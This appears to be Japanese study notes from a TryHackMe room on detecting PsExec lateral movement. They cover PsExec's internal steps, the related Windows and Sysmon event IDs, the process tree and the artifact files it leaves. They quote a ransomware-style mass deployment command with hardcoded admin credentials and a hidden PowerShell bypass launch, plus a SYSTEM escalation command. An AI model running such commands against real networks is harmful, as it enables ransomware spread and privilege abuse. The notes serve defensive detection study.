# 横方向移動（PsExec）の検出

https://tryhackme.com/room/psexeclateralmovement

## 基礎

- PsExecを使用するには、ターゲットマシンで管理者権限が必要
- RPC(TCP/135) 、SMB(TCP/445)ポート

```ps
psexec.exe \\SRV-15 -u CORP\admin -p [password] cmd.exe
```

### PsExecの内部動作

| **#** | **動作** |
| :--- | :--- |
| 1 | PsExecはSMB経由で、対象マシンの **Admin$** 共有に **PSEXESVC.exe** バイナリをコピーする。このバイナリはPsExec自体に埋め込まれている |
| 2 | PsExecは対象マシン上に、前の手順でコピーしたバイナリを実行するWindowsサービス **PSEXESVC** をリモート作成する。この際、Windows SCM APIへのRPC呼び出しを使用する |
| 3 | PsExecはRPC経由で作成したサービスを起動し、作成された **SMBパイプ** を通じてサービスと通信する。リモートコマンドの終了後、一時的なサービスを削除する |

```ps
# ランサムウェアがネットワーク内の複数のサーバーに展開した方法
PS C:\Temp> type ip-list.txt
10.0.0.2
10.0.0.5
...
PS C:\Temp> C:\psexec.exe @ip-list.txt -d cmd /c `
            "(net use q: /delete /y &; `
             net use q: \\DC-01\CORP /user:CORP\Administrator CompromisedPass1234 &; `
             powershell -ep Bypass -NoLogo -NoProfile -Windowstyle hidden -File q:\P100119.ps1"
```

### 特権昇格のための使用

```ps
# SYSTEMとしてタスクを実行できる (-s：SYSTEMアカウントでリモートプロセスを実行)
PS C:\Temp> whoami
CORP\adm-alice
PS C:\Temp> C:\psexec.exe -s -i cmd.exe
[A new CMD window will appear]

C:\Temp> whoami
nt authority\system
```

### カスタム実装

多くのC2フレームワークはカスタム実装を提供する（Microsoft署名がつかない）

## イベントログ

### PsExecのアップロード段階

| **イベントID** | **動作** |
| :--- | :--- |
| Event ID 4624（Security） | PsExecがリモートシステムに認証し、ネットワーク共有にバイナリをアップロードする。そのため、通常のSMBログインと同様に、ログオンタイプ **3** のイベント `4624` が記録される。このイベントから送信元のIPアドレス、ユーザー名、多くの場合はホスト名を確認できる |
| Event ID 5140（Security） | 有効化されている場合、イベント `5140` によってSMB経由のアップロードをさらに確認できる。ログオンイベントの直後に、同じユーザーとIPアドレスから **IPC$**、続いて **Admin$** ネットワーク共有へアクセスしたことを確認できる |
| Event ID 11（Sysmon） | SMBによるアップロードが完了し、対象ホスト上に `C:\Windows\PSEXESVC.exe` が作成される。Sysmonがインストールされていれば、イベントID `11` でファイル作成を記録できる。配置されるファイル名は、すべてのPsExecバージョンで共通 |

### サービス起動段階

| **イベントID** | **動作** |
| :--- | :--- |
| Event ID 7045（System） | PsExecが一時的なサービスを作成する。サービス名は常に `PSEXESVC` で、常にSYSTEM権限で実行され、配置された `PSEXESVC.exe` バイナリを実行する |
| Event ID 4624（Security） | 注目すべきイベント。`-u` フラグでユーザー名とパスワードを指定すると、PsExecは対象ホスト上で認証（RunAs）を実行する。その結果、イベント `4648` が生成され、その後にログオンタイプ **2** の比較的まれなイベント `4624` が記録される。詳細は[SANSのブログ記事](https://www.sans.org/blog/protecting-privileged-domain-accounts-psexec-deep-dive)を参照 |

```
C:\Windows\System32\services.exe               (NT AUTHORITY\SYSTEM)
└── C:\Windows\PSEXESVC.exe                    (NT AUTHORITY\SYSTEM)
    └── C:\Windows\System32\cmd.exe /c whoami  (CORP\Administrator)
        └── C:\Windows\System32\whoami.exe     (CORP\Administrator)
```

## アーティファクト

### PsExec バイナリ

PsExecセッションがまだオンラインであるか、正しく完了しなかった場合は、C:\Windows にバイナリが残る。  
ファイル作成イベント、Prefetch、USNジャーナルにも痕跡が残る。

### PsExec キーファイル

作成される一時ファイルの痕跡があれば、ソースホスト名が分かる。

```
C:\Windows\PSEXEC-[SOURCE-HOST]-[8-UNIQUE-CHARACTERS].key
C:\Windows\PSEXEC-MYLAPTOP-ABFLZKUP.key # Example
```

## 予防と緩和

https://tryhackme.com/room/psexeclateralmovement?taskNo=6&sharerId=674ed42e2374d1bc93db444c
